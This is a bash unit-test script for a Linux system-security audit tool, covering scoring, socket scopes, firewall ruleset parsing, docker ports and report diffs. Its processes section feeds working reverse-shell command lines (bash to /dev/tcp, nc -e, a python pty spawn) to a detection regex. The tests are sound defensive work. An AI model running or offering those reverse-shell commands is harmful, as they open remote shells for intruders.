#!/usr/bin/env bash
# Unit tests for the audit's pure functions. No root needed, nothing on the system is changed.
# Usage: bash tests/run-tests.sh        (exit code 0 = all tests passed)

set -u
TESTS_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
AUDIT_ROOT="$(dirname "$TESTS_DIR")"
AUDIT_ENTRY="${AUDIT_ROOT}/system-audit.sh"
AUDIT_LIB="${AUDIT_ROOT}/system-audit/lib"
for module in "$AUDIT_LIB"/*.sh "$AUDIT_ROOT"/system-audit/checks/*.sh; do
    # shellcheck source=/dev/null
    source "$module"
done
set +o pipefail

TMP_DIR=$(mktemp -d)
trap 'rm -rf -- "$TMP_DIR"' EXIT
FAILED=0
PASSED=0

assert_eq() {   # assert_eq NAME EXPECTED ACTUAL
    if [[ "$2" == "$3" ]]; then
        PASSED=$((PASSED + 1))
    else
        FAILED=$((FAILED + 1))
        printf 'FAIL %s\n  expected: %q\n  actual:   %q\n' "$1" "$2" "$3"
    fi
}
assert_true()  { if "${@:2}"; then PASSED=$((PASSED + 1)); else FAILED=$((FAILED + 1)); echo "FAIL $1 (expected true)"; fi; }
assert_false() { if "${@:2}"; then FAILED=$((FAILED + 1)); echo "FAIL $1 (expected false)"; else PASSED=$((PASSED + 1)); fi; }

# --- formatting and scoring ------------------------------------------------------------
assert_eq "format_duration seconds" "42s" "$(format_duration 42)"
assert_eq "format_duration minutes" "8m 24s" "$(format_duration 504)"
CRITICAL_COUNT=0 WARNING_COUNT=8
assert_eq "score with 8 warnings" "92" "$(security_score)"
CRITICAL_COUNT=1 WARNING_COUNT=40
assert_eq "warnings are capped at 25" "63" "$(security_score)"
CRITICAL_COUNT=9 WARNING_COUNT=0
assert_eq "score never below 0" "0" "$(security_score)"
assert_eq "grade A" "A" "$(score_grade 92)"
assert_eq "grade C" "C" "$(score_grade 70)"
assert_eq "grade F" "F" "$(score_grade 10)"
assert_true  "mode 755 has group/other write? no -> other exec" mode_has 755 001
assert_false "mode 755 has no group/other write" mode_has 755 022
assert_true  "mode 777 is world-writable" mode_has 777 002
assert_eq "md_escape replaces backticks" "a 'b' c" "$(md_escape 'a `b` c')"
assert_eq "plural one" "1 note" "$(plural 1 note)"
assert_eq "plural many" "0 warnings" "$(plural 0 warning)"
assert_eq "repeat_glyph" "===" "$(repeat_glyph = 3)"

# --- findings: --fix option and counters -------------------------------------------------
PASSED_COUNT=0 WARNING_COUNT=0 CRITICAL_COUNT=0 INFO_COUNT=0 TOTAL_CHECKS=0
FINDING_SEV=() FINDING_MSG=() FINDING_FIX=() FINDING_DETAILS=() FINDING_SECTION=() FINDING_SHORT=()
log_pass "fine" > /dev/null
log_warn --fix "chmod 700 /x" "loose folder" "/x (mode 755)" > /dev/null
log_info "a note" > /dev/null
assert_eq "pass and warn are checks, info is not" "2" "$TOTAL_CHECKS"
assert_eq "warn recorded" "warn" "${FINDING_SEV[0]}"
assert_eq "fix recorded" "chmod 700 /x" "${FINDING_FIX[0]}"
assert_eq "message without the option" "loose folder" "${FINDING_MSG[0]}"
assert_eq "detail recorded" "/x (mode 755)" "${FINDING_DETAILS[0]}"
assert_eq "info has no fix" "" "${FINDING_FIX[1]}"

# --- network ---------------------------------------------------------------------------
assert_eq "localhost scope" "Localhost" "$(socket_scope 127.0.0.53%lo 53 "" "")"
assert_eq "ipv6 loopback" "Localhost" "$(socket_scope '[::1]' 631 "" "")"
assert_eq "multicast is not public" "Multicast" "$(socket_scope 224.0.0.251 5353 "" "")"
assert_eq "ipv6 multicast" "Multicast" "$(socket_scope '[ff02::fb]' 5353 "" "")"
assert_eq "dhcp client is link-local" "Link-local" "$(socket_scope '[fe80::1]%wlp1s0' 546 "" "")"
assert_eq "bridge by interface" "VM-bridge" "$(socket_scope 0.0.0.0%virbr0 67 virbr0 "")"
assert_eq "bridge by address" "VM-bridge" "$(socket_scope 192.168.122.1 53 virbr0 192.168.122.1)"
assert_eq "wildcard is public" "Public" "$(socket_scope 0.0.0.0 5353 virbr0 192.168.122.1)"

UFW_RULESET='table ip filter {
	chain INPUT {
		type filter hook input priority filter; policy drop;
		counter packets 0 bytes 0 jump ufw-before-input
	}
}'
DOCKER_RULESET='table ip nat {
	chain POSTROUTING {
		type nat hook postrouting priority srcnat; policy accept;
		oifname != "docker0" ip saddr 172.17.0.0/16 masquerade
	}
}
table ip filter {
	chain FORWARD {
		type filter hook forward priority filter; policy drop;
		counter drop
	}
}'
RULES_RULESET='table inet fw {
	chain in {
		type filter hook input priority 0; policy accept;
		ct state established accept
		tcp dport 22 reject
	}
}'
assert_true  "ufw-style input chain filters" nft_filters_input "$UFW_RULESET"
assert_false "docker tables do not filter input" nft_filters_input "$DOCKER_RULESET"
assert_true  "reject rule in an input chain filters" nft_filters_input "$RULES_RULESET"

ip() { printf '%s\n' \
    "1: lo: <LOOPBACK,UP> mtu 65536 \\    link/loopback 00:00 promiscuity 0 allmulti 0" \
    "9: veth12ab@if8: <BROADCAST> mtu 1500 \\    link/ether aa promiscuity 1" \
    "3: wlp1s0: <BROADCAST,UP> \\    link/ether bb promiscuity 2"; }
assert_eq "promiscuity counter parsed" "veth12ab capture,wlp1s0 capture" "$(promisc_interfaces | paste -sd, -)"
unset -f ip

PORTS=$'web\t0.0.0.0:8080->80/tcp, [::]:8080->80/tcp\nlocal\t127.0.0.1:8072->8072/tcp\nnone\t5301/tcp'
assert_eq "docker ports on all interfaces" $'web: 0.0.0.0:8080->80/tcp\nweb: [::]:8080->80/tcp' "$(docker_exposed_ports "$PORTS")"
assert_eq "loopback-only ports are fine" "" "$(docker_exposed_ports $'local\t127.0.0.1:8072->8072/tcp')"

# --- processes -------------------------------------------------------------------------
rs() { grep -Eq "$REVERSE_SHELL_RE" <<< "$1"; }
assert_true  "bash to /dev/tcp" rs "artem 1 bash -c bash -i >& /dev/tcp/10.0.0.1/4444 0>&1"
assert_true  "netcat -e" rs "root 2 nc -e /bin/sh 10.0.0.1 4444"
assert_true  "python pty" rs "root 3 python3 -c import pty,socket;pty.spawn('/bin/sh')"
assert_false "ssh with a key file" rs "artem 4 ssh -i /home/artem/.ssh/id_ed25519 host"
assert_false "interactive zsh" rs "artem 5 /usr/bin/zsh -i"
assert_false "plain bash -i" rs "artem 6 bash -i"

# --- persistence ---------------------------------------------------------------------
assert_eq "program of a plain exec line" "/usr/bin/foo" "$(unit_program "/usr/bin/foo --bar")"
assert_eq "script run by an interpreter" "/home/u/x.py" "$(unit_program "/usr/bin/python3 /home/u/x.py arg")"
assert_eq "interpreter with an option" "/usr/bin/python3" "$(unit_program "/usr/bin/python3 -m http.server")"

# --- mounts and kernels ----------------------------------------------------------------
assert_true  "/media is external" is_external_mount /media/artem/SD-512
assert_true  "/run/media is external" is_external_mount /run/media/user/disk
assert_false "/home is not external" is_external_mount /home
assert_false "/mediaserver is not external" is_external_mount /mediaserver

# --- comparison with the previous run ----------------------------------------------------
REPORT_DIR="$TMP_DIR/reports"
mkdir -p "$REPORT_DIR"
cat > "$REPORT_DIR/audit-2026-01-01_10-00-00.findings" <<'FINDINGS'
#	version=5.0	quick=false	interrupted=false	score=90
S	Network
S	Files
F	warn	Network	avahi is listening
F	warn	Files	Old warning that will be fixed
F	warn	Files	Filesystems at least 80% full:
D	warn	Files	Filesystems at least 80% full:	/data: 85% used
F	crit	Network	Ports open:
D	crit	Network	Ports open:	tcp 22
FINDINGS
FINDINGS_FILE="$REPORT_DIR/audit-2026-01-02_10-00-00.findings"
cat > "$FINDINGS_FILE" <<'FINDINGS'
#	version=5.0	quick=false	interrupted=false	score=80
S	Network
S	Files
F	warn	Network	avahi is listening
F	warn	Network	A brand new warning
F	warn	Files	Filesystems at least 80% full:
D	warn	Files	Filesystems at least 80% full:	/data: 91% used
F	crit	Network	Ports open:
D	crit	Network	Ports open:	tcp 22
D	crit	Network	Ports open:	tcp 23
FINDINGS
QUICK_MODE=false SECTION_TOTAL=2 CRITICAL_COUNT=0 WARNING_COUNT=0
compare_with_previous
assert_eq "previous run label" "2026-01-01 10:00" "$PREV_LABEL"
assert_eq "previous score" "90" "$PREV_SCORE"
assert_eq "one new finding" "1" "$(change_count NEW)"
assert_eq "one finding with a new item" "1" "$(change_count ITEM)"
assert_eq "one resolved finding" "1" "$(change_count GONE)"
assert_true "numbers alone are no change" bash -c '! grep -q "91%" <<< "$1"' _ "$CHANGES"
assert_true "new item is tcp 23" matches $'ITEM\tcrit\tNetwork\tPorts open:\ttcp 23' "$CHANGES"

# An interrupted or quick run is never the baseline of a full run
sed -i 's/interrupted=false/interrupted=true/' "$REPORT_DIR/audit-2026-01-01_10-00-00.findings"
PREV_LABEL="" CHANGES=""
compare_with_previous
assert_eq "interrupted run is skipped" "" "$PREV_LABEL"

# --- shellcheck (optional) ---------------------------------------------------------------
SHELLCHECK=${SHELLCHECK:-$(command -v shellcheck || echo "$HOME/Labolatory/claude/tmp/shellcheck-venv/bin/shellcheck")}
if [[ -x "$SHELLCHECK" ]]; then
    cat "$AUDIT_LIB"/*.sh "$AUDIT_ROOT"/system-audit/checks/*.sh > "$TMP_DIR/all.sh"
    if "$SHELLCHECK" -s bash -S warning "$TMP_DIR/all.sh" "$AUDIT_ENTRY" > "$TMP_DIR/shellcheck.txt"; then
        PASSED=$((PASSED + 1))
    else
        FAILED=$((FAILED + 1))
        echo "FAIL shellcheck:"
        head -n 40 "$TMP_DIR/shellcheck.txt"
    fi
else
    echo "shellcheck not found - static analysis skipped"
fi

echo "${PASSED} passed, ${FAILED} failed"
[[ "$FAILED" -eq 0 ]]
